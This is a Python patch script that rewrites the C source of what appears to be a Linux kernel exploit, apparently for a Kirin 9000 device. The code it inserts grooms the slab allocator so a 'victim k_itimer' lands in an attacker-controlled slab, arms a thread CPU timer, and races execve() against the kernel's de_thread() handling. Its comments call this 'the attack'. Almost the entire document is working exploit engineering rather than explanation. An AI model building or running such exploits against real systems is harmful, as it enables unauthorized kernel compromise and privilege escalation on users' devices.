p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

old_exec = s[s.index('static void *exec_thread_fn(void *arg)'):s.index('static void child_main(void)')]
new_exec = '''static void *exec_thread_fn(void *arg)
{
    timer_t t;
    struct sigevent ev;
    struct itimerspec its;
    char c;
    (void)arg;

    pin_cpu(5);
    /* Report our tid first: the parent needs it to poll tgkill() for the
     * de_thread() exchange.  Then wait for 'P' -- the parent allocates the
     * prefill batch *now*, so the victim k_itimer below is served from a slab
     * that is entirely ours (and therefore can become empty later). */
    g_etid = (pid_t)syscall(SYS_gettid);
    write_all(g_fd_to_parent, &g_etid, sizeof(g_etid));

    if (read_all(g_fd_from_parent, &c, 1) != 0 || c != 'P')
        _exit(0);

    memset(&ev, 0, sizeof(ev));
    ev.sigev_notify = SIGEV_NONE;
    if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &t) != 0)
        logf_("  [!] timer_create failed: %d\\n", errno);
    memset(&its, 0, sizeof(its));
    /* 200 ms of *own* CPU time: armed, never expires during the attack. */
    its.it_value.tv_nsec = 200 * 1000 * 1000;
    if (timer_settime(t, 0, &its, NULL) != 0)
        logf_("  [!] timer_settime failed: %d\\n", errno);

    c = 'T';
    write_all(g_fd_to_parent, &c, 1);

    if (read_all(g_fd_from_parent, &c, 1) != 0)
        _exit(0);

    {
        char *const argv[] = { (char *)"t98260", (char *)"--execed", NULL };
        execve("/proc/self/exe", argv, NULL);
    }
    _exit(0);
}

'''
s = s.replace(old_exec, new_exec)

# parent side: prefill between "VMAs ready" and "arm the timer"
s = s.replace('''        if (read_all(c2p[0], &g_etid, sizeof(g_etid)) != 0 || g_etid <= 0) {
            logf_("round%d: no etid from child\\n", idx);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }''',
'''        /* the child is parked right before timer_create(): fill the cache now
         * so the victim lands in a slab made only of our objects */
        prefill_on_cpu5(cfg->prefill);

        if (read_all(c2p[0], &g_etid, sizeof(g_etid)) != 0 || g_etid <= 0) {
            logf_("round%d: no etid from child\\n", idx);
            kill(c, SIGKILL);
            waitpid(c, NULL, 0);
            close(c2p[0]);
            close(p2c[1]);
            return 0;
        }
        /* let the child arm its per-thread CPU timer */
        tag = 'P';
        write_all(p2c[1], &tag, 1);''')

# the per-round prefill in main() must not run any more (run_round does it)
s = s.replace('''        prefill_on_cpu5(cfg.prefill);
        done = run_round(&cfg, r);''',
              '''        done = run_round(&cfg, r);''')

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
